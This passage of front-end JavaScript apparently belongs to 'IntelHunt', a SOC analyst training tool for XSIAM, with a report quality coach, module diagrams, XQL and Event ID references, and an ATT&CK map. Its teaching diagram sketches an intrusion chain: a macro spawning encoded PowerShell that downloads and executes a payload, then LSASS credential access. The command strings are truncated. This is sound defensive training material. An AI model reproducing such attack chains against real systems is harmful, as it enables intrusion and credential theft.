  });
  out.push("",f==="md"?"_Prepared with IntelHunt_":"Prepared with IntelHunt");
  return out.join("\n");
}
function quality(){
  const v=id=>$("#"+id).value.trim(),acts=ACTS.filter((a,i)=>$("#ra"+i).checked);
  const iocN=IOC_ROWS(extract(v("rIoc"))).reduce((n,x)=>n+x[1].length,0),fp=/False|Benign/.test(v("rVerdict"));
  const c=[[!!v("rId"),"Incident ID","Copy it from the XSIAM incident so others can find the case."],[!!v("rAnalyst"),"Analyst name","Reports need an owner."],[COR.length>0,"Alerts in the correlator","Add the incident's alerts in the Incident Correlator, or load a Log Lab scenario."],
   [!!v("rHosts"),"Affected hosts","List every host involved."],[!!v("rWindow")||RTL.length>0,"Time window","Give the first and last malicious event times in UTC."]];
  if(rTpl!=="exec")c.push([!!v("rUsers"),"Affected accounts","Name every account involved."],[iocN>0,"Indicators","Paste the IPs, domains and hashes you found."]);
  if(rTpl==="intern"){c.push([v("rNotes").length>=80,"Case summary in your own words (80+ characters)","Describe who, what, where and when without copying the scenario brief."],[v("rLearn").length>=40,"What you learned (40+ characters)","Name one concrete thing you learned, for example a field or an Event ID."],[v("rAsk").length>=10,"A question for your mentor","Asking is part of learning. Write one real question."],[v("rStatus")!=="Open – investigating"||v("rVerdict")!=="Inconclusive","A decision","Pick a verdict and status you can defend."])}
  else{c.push([v("rNotes").length>=40,"Analyst notes","Explain the key finding in two or three sentences."],[fp||acts.length>0,"Actions taken","Tick what has been done, or mark the verdict as false positive."])}
  const ok=c.filter(x=>x[0]).length,p=Math.round(ok/c.length*100);
  const g=p>=90?["A","Ready for your lead","var(--low)"]:p>=70?["B","Almost there","var(--med)"]:p>=50?["C","Needs work","var(--high)"]:["D","Incomplete","var(--crit)"];
  $("#rQual").innerHTML=`<div class="panel-h"><h3>Quality coach</h3><span class="score">${ok}/${c.length} checks</span></div>
   <div class="qc"><div class="qc-g" style="--c:${g[2]};--p:${p}"><b>${g[0]}</b><span>${p}%</span></div><div><b style="font-size:15px">${g[1]}</b><p class="muted small" style="margin:4px 0 0">${rTpl==="intern"?"Reach 90% to earn the Report writer badge in the Intern Academy.":"The coach checks what a lead needs to act on the report."}</p></div></div>
   <ul class="qcl">${c.map(x=>`<li class="${x[0]?"ok":"no"}"><span>${x[0]?"✓":"✗"}</span><div><b>${esc(x[1])}</b>${x[0]?"":`<small>${esc(x[2])}</small>`}</div></li>`).join("")}</ul>`;
  if(rTpl==="intern"&&p>=90&&window.academyEvent)window.academyEvent("report90");
}
function buildReport(){$("#rOut").value=renderReport(rSections(),rFmt);quality()}
$$("#v-report input, #v-report select:not(#rScen), #v-report textarea:not(#rOut)").forEach(e=>e.addEventListener("input",buildReport));
$$("#rActs input").forEach(e=>e.addEventListener("change",buildReport));
$("#rCopy").onclick=()=>copyText($("#rOut").value,$("#rOut"));
$$("#rFmt .seg")[0].classList.add("on");$$("#rTpl .seg")[0].classList.add("on");

/* ================= XSIAM Deep Dive ================= */
$("#xFlow").innerHTML=DG.layers([
 {t:"Data sources",s:"Everything that produces telemetry",chips:[["Endpoints"],["Servers"],["Network"],["Identity"],["Cloud"],["Applications"]]},
 {t:"Ingestion",s:"How data arrives",chips:[["XSIAM agent"],["Broker VM"],["Collectors"],["APIs & syslog"]]},
 {t:"Data lake",s:"Parsed, stored, normalized",chips:[["Parsing rules","datasets"],["Datasets · xdr_data","datasets"],["XDM data model","datasets"]]},
 {t:"Detection engines",s:"Turn data into alerts",tone:"gold",chips:[["Analytics (ML)","analytics"],["BIOC rules","bioc"],["IOC rules","bioc"],["Correlation rules","bioc"],["Identity (ITDR)","identity"],["Attack surface","asm"]]},
 {t:"Incidents",s:"Alerts grouped and scored",tone:"gold",chips:[["Alert grouping","incidents"],["Incident score","incidents"],["Overview tabs","overview"],["Exclusions & scoring","tuning"]]},
 {t:"Automation",s:"Before and with the analyst",chips:[["Playbooks","playbooks"],["Threat Intel Management","tim"]]},
 {t:"Analyst workbench",s:"Investigate and respond",tone:"gold",chips:[["Causality View","causality"],["Timeline","timeline"],["Query Builder · XQL","xql"],["Asset Inventory","assets"],["Host Insights","vuln"],["Action Center","action"],["Live Terminal","live"],["Dashboards","dash"]]}
]);
const MODDG={
 incidents:()=>`<div class="dg-cap">From noise to one incident</div>`+DG.funnel([{t:"Raw events",v:"billions",w:100,s:"Every process, connection, login and log line"},{t:"Alerts & insights",v:"hundreds",w:78,s:"Detections from analytics, BIOC, IOC, correlation"},{t:"Grouped",v:"by causality, host, user, IOC, time",w:58,s:"Related alerts are stitched together"},{t:"Incidents",v:"a handful",w:40,s:"One attack story per incident"},{t:"Scored & prioritized",v:"work top-down",w:26,s:"The score tells you what to open first"}]),
 overview:()=>`<div class="dg-cap">Incident tabs and the question each answers</div>`+DG.flow([{t:"Overview",s:"How bad and which stages?"},{t:"Key Assets & Artifacts",s:"Which hosts, users, IOCs?"},{t:"Alerts & Insights",s:"What fired, and the quiet steps"},{t:"Timeline",s:"In what order?"},{t:"Executions",s:"What did automation run?"},{t:"Work Plan",s:"Which playbook tasks?"},{t:"War Room",s:"What did the team do?",tone:"gold"}],{compact:true}),
 causality:()=>`<div class="dg-cap">Example causality chain (CGO at the top)</div>`+DG.tree({k:"CGO",t:"winword.exe",s:"user opened invoice.docm",tag:"root cause",tone:"gold",c:[{k:"PROC",t:"cmd.exe /c powershell …",s:"spawned by the document macro",c:[{k:"PROC",t:"powershell.exe -enc JABz…",s:"decoded: download + execute",c:[{k:"NET",t:"198.51.100.7:443",s:"outbound connection",tone:"net"},{k:"FILE",t:"C:\\Users\\Public\\svc.exe",s:"payload written",tone:"file"},{k:"PROC",t:"svc.exe",s:"unsigned, rare",c:[{k:"!",t:"OpenProcess → lsass.exe",s:"credential access",tag:"alert fired here",tone:"crit"}]}]}]}]}),
 timeline:()=>`<div class="dg-cap">Read the hour around the alert</div><div class="tl2wrap">`+DG.timeline([{x:3,at:"-58 min",t:"Email link clicked"},{x:16,at:"-41 min",t:"File downloaded"},{x:30,at:"-22 min",t:"PowerShell runs hidden"},{x:42,at:"-9 min",t:"Recon commands"},{x:55,at:"0",t:"ALERT: LSASS access",tone:"crit"},{x:68,at:"+6 min",t:"SMB to 3 hosts"},{x:81,at:"+14 min",t:"Scheduled task created",tone:"gold"},{x:95,at:"+27 min",t:"Upload to rare domain"}],{labels:["Delivery: look back at least 1 hour","Spread and persistence: look forward"]})+`</div>`,
 xql:()=>`<div class="dg-cap">Anatomy of a query</div>`+pipeHtml(),
 datasets:()=>`<div class="dg-cap">One log line's journey</div>`+DG.flow([{t:"Raw log",s:"Text from a source"},{t:"Parsing rule",s:"Splits into fields"},{t:"Dataset",s:"Stored per source"},{t:"Modeling rule",s:"Maps to XDM names"},{t:"XDM",s:"Same field names for all sources"},{t:"One query, every source",tone:"gold",s:"datamodel | filter xdm…"}],{compact:true}),
 analytics:()=>`<div class="dg-cap">How behavioral detection decides</div>`+DG.flow([{t:"Learn",s:"Baseline per user, host, peer group"},{t:"Observe",s:"New activity arrives"},{t:"Compare",s:"How far from normal?"},{t:"Score",s:"Rarity + risk of the action"},{t:"Alert",s:"With the baseline explained",tone:"gold"}],{compact:true}),
 bioc:()=>`<div class="dg-cap">Four ways XSIAM detects</div>`+DG.mindmap("Detection",[{t:"BIOC rule",s:"A behavior pattern: who did what"},{t:"IOC rule",s:"A known bad hash, IP or domain"},{t:"Correlation rule",s:"A scheduled XQL query on any dataset"},{t:"Analytics",s:"Machine learning on baselines"}],{kicker:"Rule types"}),
 tim:()=>`<div class="dg-cap">What one indicator connects to</div>`+DG.mindmap("Indicator",[{t:"Reputation & verdict",s:"Malicious, suspicious, benign"},{t:"Source feeds",s:"Who reported it and when"},{t:"Related indicators",s:"Domains, IPs, hashes in the same campaign"},{t:"Seen in your environment",s:"Hosts, first and last seen"},{t:"Incidents",s:"Every incident it appeared in"},{t:"Expiration",s:"When it stops being trusted"}],{kicker:"TIM"}),
 identity:()=>`<div class="dg-cap">Questions to ask about an identity</div>`+DG.mindmap("User",[{t:"Normal hosts",s:"Where does it usually log in?"},{t:"Normal hours",s:"When is it usually active?"},{t:"Privileges",s:"Admin, service, executive?"},{t:"Risk trend",s:"Rising risk score?"},{t:"Recent changes",s:"Groups, MFA, password"},{t:"Peers",s:"Does it behave like its team?"}],{kicker:"Identity"}),
 action:()=>`<div class="dg-cap">Recommended response order</div>`+DG.flow([{t:"Capture",s:"Live Terminal: processes, connections",tone:"steel"},{t:"Retrieve",s:"Pull the file for analysis",tone:"steel"},{t:"Isolate",s:"Cut the host off, keep telemetry",tone:"crit"},{t:"Terminate",s:"Kill the process tree",tone:"crit"},{t:"Quarantine",s:"Remove the file",tone:"high"},{t:"Block",s:"Hash to block list",tone:"low"}],{compact:true}),
 live:()=>`<div class="dg-cap">What to collect, in order of volatility</div>`+DG.flow([{t:"Processes",s:"What is running now"},{t:"Connections",s:"Who it talks to now"},{t:"Autoruns",s:"Tasks, services, keys"},{t:"Files",s:"Dropped tools and scripts"},{t:"Then isolate",tone:"gold",s:"Volatile data is saved"}],{compact:true}),
 playbooks:()=>`<div class="dg-cap">A typical triage playbook</div>`+DG.flow([{t:"Incident created"},{t:"Enrich",s:"Reputation, user, asset"},{t:"Triage",s:"Known FP? Duplicate?"},{t:"Notify",s:"Owner and analyst"},{t:"Approve",s:"Human decision",tone:"gold"},{t:"Contain",s:"Isolate, block, disable",tone:"crit"}],{compact:true}),
 tuning:()=>`<div class="dg-cap">Pick the right tuning tool</div>`+DG.flow([{t:"Exclusion",s:"Hide matching alerts entirely",tone:"high"},{t:"Exception",s:"Stop one detection for one process / host group",tone:"steel"},{t:"Scoring rule",s:"Raise or lower incident priority",tone:"low"}],{compact:true}),
 assets:()=>`<div class="dg-cap">How an asset changes priority</div>`+DG.flow([{t:"Workstation",s:"Normal priority"},{t:"Server",s:"Higher: shared services",tone:"high"},{t:"Domain controller / crown jewel",s:"Highest: escalate fast",tone:"crit"}],{compact:true})
};
let curX="incidents";
function renderX(){
  const m=XSIAM.find(x=>x.id===curX);
  $("#xToc").innerHTML=XSIAM.map(x=>`<button class="${x.id===curX?"on":""}" data-id="${x.id}">${esc(x.name)}</button>`).join("");
  $$("#xToc button").forEach(b=>b.onclick=()=>{curX=b.dataset.id;renderX();if(innerWidth<900)$("#xCard").scrollIntoView({behavior:"smooth"})});
  const used=A.filter(a=>a.w.some(w=>L2X[w[0]]===m.id));
  $("#xCard").innerHTML=`<div><div class="eyebrow">XSIAM module</div><h2 style="margin-top:6px">${esc(m.name)}</h2><div class="where" style="margin-top:6px">${esc(m.where)}</div></div>
   <p>${esc(m.what)}</p>
   ${MODDG[m.id]?`<div>${MODDG[m.id]()}</div>`:""}
   <div><div class="dg-cap">Insights you can extract</div>${DG.mindmap(m.name,m.insights.map(t=>({t})),{kicker:"XSIAM"})}</div>
   <div><div class="dg-cap">Analyst tips</div><div class="cards">${m.tips.map((t,i)=>`<div class="card"><span class="ci">${i+1}</span><span style="color:var(--fg)">${esc(t)}</span></div>`).join("")}</div></div>
   ${used.length?`<div><div class="dg-cap">Alerts that use this view (${used.length})</div><div class="row">${used.slice(0,12).map(a=>`<button class="chip" data-go="alert:${esc(a.n)}">${esc(a.n)}</button>`).join("")}${used.length>12?`<span class="muted small">+${used.length-12} more</span>`:""}</div></div>`:""}`;
  requestAnimationFrame(()=>DG.redraw($("#xCard")));
}
function openX(id){curX=id;renderX();go("xsiam")}
function pipeHtml(){
  const rows=[["data lake","All datasets",100,"billions of rows"],["config timeframe","Last 24 hours",80,"time window first"],["dataset","xdr_data",64,"one source"],["filter","event_type + host + regex",42,"thousands"],["alter / fields","Shape the columns",42,"same rows, fewer columns"],["comp","count() by host",22,"one row per group"],["sort / limit","Top 20",12,"answer"]];
  return `<div class="pipe">${rows.map((r,i)=>`<div class="pipe-r${i===rows.length-1?" res":""}"><code>${esc(r[0])}</code><div class="pipe-b" style="--w:${r[2]}%" title="${esc(r[3])}">${esc(r[1])} · <span class="muted" style="margin-left:4px">${esc(r[3])}</span></div></div>`).join("")}</div>`;
}

/* ================= XQL Reference ================= */
$("#xqlPipe").innerHTML=pipeHtml();
$("#xqlStages").innerHTML=`<tr><th>Stage</th><th>What it does</th><th>Example</th></tr>`+XQL_STAGES.map(s=>`<tr><td class="mono" style="color:var(--gold)">${esc(s[0])}</td><td>${esc(s[1])}</td><td><code class="inline">${esc(s[2])}</code></td></tr>`).join("");
$("#xqlFuncs").innerHTML=`<tr><th>Function</th><th>Use</th></tr>`+XQL_FUNCS.map(s=>`<tr><td class="mono" style="color:var(--gold);white-space:normal">${esc(s[0])}</td><td>${esc(s[1])}</td></tr>`).join("");
$("#xqlFields").innerHTML=XQL_FIELDS.map(([g,f])=>`<div><div class="dim small" style="font-weight:700;letter-spacing:.12em;text-transform:uppercase;margin-bottom:6px">${esc(g)}</div><div class="row">${f.map(x=>`<span class="tag">${esc(x)}</span>`).join("")}</div></div>`).join("");
$("#xqlPat").innerHTML=XQL_PATTERNS.map((p,i)=>`<div style="margin-bottom:16px"><h4 style="margin-bottom:3px">${esc(p[0])}</h4><p class="muted small" style="margin:0 0 8px">${esc(p[1])}</p><div id="xp${i}"></div></div>`).join("");
XQL_PATTERNS.forEach((p,i)=>xqlBlocks($("#xp"+i),[["Query",p[2]]]));

/* ================= Event IDs ================= */
function renderEvents(){
  const q=$("#evq").value.trim().toLowerCase();
  const rows=EVENTS.filter(e=>!q||String(e[0]).includes(q)||(e[1]+" "+e[2]+" "+e[3]).toLowerCase().includes(q));
  $("#evT").innerHTML=`<tr><th>ID</th><th>Log</th><th>Event</th><th>Why the SOC cares</th><th></th></tr>`+rows.map(e=>`<tr><td class="mono" style="color:var(--gold)">${e[0]}</td><td class="muted">${e[1]}</td><td><b>${esc(e[2])}</b></td><td>${esc(e[3])}</td><td><button class="btn ghost sm" data-id="${e[0]}">Hunt</button></td></tr>`).join("")||`<tr><td colspan="5" class="muted">No event matches "${esc(q)}".</td></tr>`;
  $$("#evT button").forEach(b=>b.onclick=()=>{const e=EVENTS.find(x=>String(x[0])===b.dataset.id);$("#evX").hidden=false;$("#evXt").textContent=`Event ${e[0]}: ${e[2]}`;xqlBlocks($("#evXq"),[["Recent events",X("7d")+`| filter event_type = ENUM.EVENT_LOG and action_evtlog_event_id = ${e[0]}\n| fields _time, agent_hostname, action_evtlog_message\n| sort desc _time`],["Volume per host",X("7d")+`| filter event_type = ENUM.EVENT_LOG and action_evtlog_event_id = ${e[0]}\n| comp count() as events by agent_hostname\n| sort desc events`]]);$("#evX").scrollIntoView({behavior:"smooth"})});
}
$("#evq").addEventListener("input",renderEvents);
$("#evLT").innerHTML=[[2,"Interactive","Keyboard at the machine",0],[3,"Network","Shares, remote services, PsExec",0],[4,"Batch","Scheduled tasks",0],[5,"Service","Service started by SCM",0],[7,"Unlock","Workstation unlocked",0],[8,"Network cleartext","Password sent in clear (IIS basic auth)",1],[9,"New credentials","runas /netonly · pass-the-hash",1],[10,"Remote interactive","RDP session",1],[11,"Cached","Offline domain logon",0]].map(l=>`<div class="lt${l[3]?" warn":""}"><b>${l[0]}</b><strong>${l[1]}</strong><span>${l[2]}</span></div>`).join("");

/* ================= Guide ================= */
$("#gToc").innerHTML=GUIDE.map((g,i)=>`<button data-i="${i}" class="${i===0?"on":""}">${esc(g.t)}</button>`).join("");
const WF_TOOLS=[[["Command Center","home"],["Intern Academy","academy"]],[],[["Alert Hunt","hunt"]],[["Alert Hunt","hunt"],["Ask → XQL","ask"]],[["Incident Correlator","correlate"]],[["Command Analyzer","cmd"],["Log Parser","logparse"],["IOC Hunter","ioc"]],[["Verdict Copilot","copilot"]],[["Alert Hunt","hunt"]],[["Report Builder","report"]]];
const MOST=[["Go to the root","Open Causality View and climb to the Causality Group Owner. The attack started there, not at the alerting process."],["Decode everything","Encoded PowerShell, base64 and obfuscation hide intent. Paste the command into the Command Analyzer."],["Always ask: where else?","Run every hash, IP, domain and command across all hosts with XQL. One alert is often one of many silent hits."],["Look before and after","Timeline: one hour before the first alert finds delivery; after the last alert finds persistence and spread."],["Check the identity","Privileged? Normal host? Normal time? Credential alerts are about the account more than the host."],["Read the Insights tab","Low-severity insights are the quiet steps that connect the loud alerts."],["Predict the next move","Use the kill chain position and the Incident Correlator to hunt the stage that usually comes next."],["Write as you go","Notes in the War Room become the report and save the next analyst hours."]];
const NOTE=[["Verdict","Verdict and confidence in one line"],["What happened","Who, what, where, when in plain words"],["Evidence","Each finding with the XSIAM view or query that shows it"],["Scope","Affected assets and accounts"],["Actions","Done, and still needed"],["IOCs","Refanged and ready for blocking"]];
const GR=[
 ()=>DG.mindmap("Alert name",[{t:"Plain-language explanation",go:"hunt"},{t:"MITRE ATT&CK mapping",go:"matrix"},{t:"Insights it can give you",go:"hunt"},{t:"Hunt path in XSIAM",s:"what to look for at each step",go:"hunt"},{t:"Ready XQL hunts",go:"ask"},{t:"False positive & escalation",go:"copilot"},{t:"Response playbook",go:"report"},{t:"Kill chain neighbours",go:"correlate"}],{kicker:"You type",sub:"IntelHunt returns all of this"}),
 ()=>DG.stepper(GUIDE[1].steps.map((st,i)=>({k:"Step "+(i+1),t:st[0],s:st[1],chips:WF_TOOLS[i]}))),
 ()=>DG.mindmap("Triage",GUIDE[2].steps.map(st=>({t:st[0],s:st[1]})),{num:true,kicker:"7 questions",sub:"Answer all seven before deciding"}),
 ()=>DG.graph("Alert",[{id:"host",t:"Host",s:"Asset Inventory · Timeline · Causality",learn:GUIDE[3].table[0][2],x:150,y:80,go:"x:assets"},{id:"user",t:"User",s:"Identity view · XDM auth logs",learn:GUIDE[3].table[1][2],x:450,y:60,go:"x:identity"},{id:"proc",t:"Process",s:"Causality View · Command Analyzer",learn:GUIDE[3].table[2][2],x:750,y:80,go:"cmd"},{id:"hash",t:"File hash",s:"Threat Intel · fleet XQL",learn:GUIDE[3].table[3][2],x:750,y:360,go:"x:tim"},{id:"ip",t:"IP address",s:"Threat Intel · XDM network",learn:GUIDE[3].table[4][2],x:450,y:380,go:"ioc"},{id:"dom",t:"Domain",s:"DNS XQL · Threat Intel",learn:GUIDE[3].table[5][2],x:150,y:360,go:"ioc"}],[["host","user"],["user","proc"],["host","proc"],["proc","hash"],["proc","ip"],["ip","dom"],["host","dom"]])+`<div class="tblwrap" style="margin-top:14px"><table class="t"><tr><th>Entity</th><th>What you learn</th></tr>${GUIDE[3].table.map(r=>`<tr><td><b>${esc(r[0])}</b></td><td>${esc(r[2])}</td></tr>`).join("")}</table></div>`,
 ()=>`<div class="cards">${MOST.map((m,i)=>`<div class="card"><span class="ci">${i+1}</span><b>${esc(m[0])}</b><span>${esc(m[1])}</span></div>`).join("")}</div>`,
 ()=>`<div class="doc">${NOTE.map((n,i)=>`<div class="doc-s"><span class="n">${String(i+1).padStart(2,"0")}</span><div><b>${esc(n[0])}</b><span>${esc(n[1])}</span></div></div>`).join("")}</div>`,
 ()=>`<div class="tblwrap"><table class="t"><tr><th>Keys</th><th>Action</th><th>What it does</th></tr>${GUIDE[6].table.map(r=>`<tr><td><kbd>${esc(r[0])}</kbd></td><td><b>${esc(r[1])}</b></td><td class="muted">${esc(r[2])}</td></tr>`).join("")}</table></div>`
];
const GSUB=["One input, a complete hunting plan","Your shift from start to report. Click a tool to open it.","Center: the decision. Around it: the questions that lead there.","Start from the alert, pivot outward. Click a node to open the matching tool.","Eight habits that turn one alert into the full picture","The shape of a note the next analyst can act on","Work faster without the mouse"];
$("#gBody").innerHTML=GUIDE.map((g,i)=>`<div class="panel gsec" id="g${i}"><div><h2 style="font-size:28px">${esc(g.t)}</h2><p class="muted" style="margin-top:4px">${esc(GSUB[i]||"")}</p></div>${GR[i]?GR[i]():""}</div>`).join("");
$$("#gBody .vt-chips .chip").forEach(c=>c.onclick=e=>{e.stopPropagation();go(c.dataset.go)});
$$("#gToc button").forEach(b=>b.onclick=()=>{$$("#gToc button").forEach(x=>x.classList.toggle("on",x===b));$("#g"+b.dataset.i).scrollIntoView({behavior:"smooth",block:"start"})});

/* ================= ATT&CK Map ================= */
(()=>{const rows=TACTICS.map(t=>{const l=A.filter(a=>a.ta===t[0]);return [t[1],["Critical","High","Medium","Low"].map(v=>l.filter(a=>a.s===v).length),l.length]});const mx=Math.max(...rows.map(r=>r[2]));
$("#mBars").innerHTML=`<div class="hb">${rows.map(([n,c,tot])=>`<div class="hb-r"><span>${esc(n)}</span><span class="hb-t" style="display:flex">${c.map((v,i)=>v?`<i style="width:${v/mx*100}%;border-radius:0;background:${["var(--crit)","var(--high)","var(--med)","var(--low)"][i]}" title="${v} ${["Critical","High","Medium","Low"][i]}"></i>`:"").join("")}</span><span class="mono">${tot}</span></div>`).join("")}</div>`})();
$("#mx").innerHTML=TACTICS.map(([id,nm])=>{const list=A.filter(a=>a.ta===id).sort((p,q)=>SEVN[q.s]-SEVN[p.s]);
  return `<div class="mxc"><div class="mxh">${nm}<small>${id} · ${list.length} alerts</small></div>${list.map(a=>`<button class="tech" style="--sc:${sevColor[a.s]}" data-n="${esc(a.n)}" title="${esc(a.n)}"><span class="id">${a.t}</span>${esc(a.tn.split(": ").pop())}</button>`).join("")}</div>`}).join("");
$$(".tech").forEach(b=>b.onclick=()=>openAlert(byName(b.dataset.n)));

/* ================= Command palette ================= */
const PAL=[...NAV.flatMap(g=>g[1].map(([id,nm])=>({k:"Tool",t:nm,run:()=>go(id)}))),
 ...A.map(a=>({k:a.c,t:a.n,s:a.k+" "+a.t,run:()=>openAlert(a)})),
 ...XSIAM.map(m=>({k:"XSIAM",t:m.name,run:()=>openX(m.id)})),
 ...GUIDE.map((g,i)=>({k:"Guide",t:g.t,run:()=>{go("guide");setTimeout(()=>$("#g"+i).scrollIntoView(),50)}}))];
let palHi=0,palRes=[];
function openPal(){closeMenu();$("#pal").hidden=false;$("#palIn").value="";drawPal();$("#palIn").focus()}
function closePal(){$("#pal").hidden=true}
function drawPal(){
  const q=$("#palIn").value.trim().toLowerCase();
  palRes=(q?PAL.filter(p=>(p.t+" "+(p.s||"")+" "+p.k).toLowerCase().includes(q)||q.split(/\s+/).every(w=>(p.t+" "+(p.s||"")).toLowerCase().includes(w))):PAL.slice(0,14)).slice(0,30);
  palHi=Math.min(palHi,Math.max(0,palRes.length-1));
  $("#palRes").innerHTML=palRes.map((p,i)=>`<button data-i="${i}" class="${i===palHi?"on":""}"><span>${esc(p.t)}</span><span class="k">${esc(p.k)}</span></button>`).join("")||'<div class="muted" style="padding:14px 18px">No match.</div>';
  $$("#palRes button").forEach(b=>b.onclick=()=>{closePal();palRes[+b.dataset.i].run()});
}
$("#palIn").addEventListener("input",()=>{palHi=0;drawPal()});
$("#palIn").addEventListener("keydown",e=>{
  if(e.key==="ArrowDown"){palHi=Math.min(palHi+1,palRes.length-1);drawPal();e.preventDefault()}
  else if(e.key==="ArrowUp"){palHi=Math.max(palHi-1,0);drawPal();e.preventDefault()}
  else if(e.key==="Enter"&&palRes[palHi]){closePal();palRes[palHi].run()}
  else if(e.key==="Escape")closePal();
});
$("#pal").addEventListener("click",e=>{if(e.target.id==="pal")closePal()});
$("#openPal").onclick=openPal;
document.addEventListener("keydown",e=>{
  const t=document.activeElement.tagName;
  if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==="k"){e.preventDefault();$("#pal").hidden?openPal():closePal()}
  else if(e.key==="/"&&!["INPUT","TEXTAREA","SELECT"].includes(t)){e.preventDefault();if(location.hash==="#hunt")$("#q").focus();else{go("home");setTimeout(()=>$("#hq").focus(),30)}}
  else if(e.key==="Escape"&&!$("#pal").hidden)closePal();
});

/* ================= init ================= */
["Phishing Link Clicked","Suspicious PowerShell Encoded Command","Credential Dumping via LSASS Access","Remote Execution over SMB (PsExec-style)"].forEach(n=>COR.push(byName(n)));
renderCor();
$("#hIn").value=SAMPLE;runHunt();
$("#cmdIn").value=CMD_SAMPLE;analyzeCmd();
$("#aq").value=EX[0];buildAsk(EX[0]);
renderX();renderEvents();setCop(cop);
openAlert(byName("Credential Dumping via LSASS Access"),false);
route();
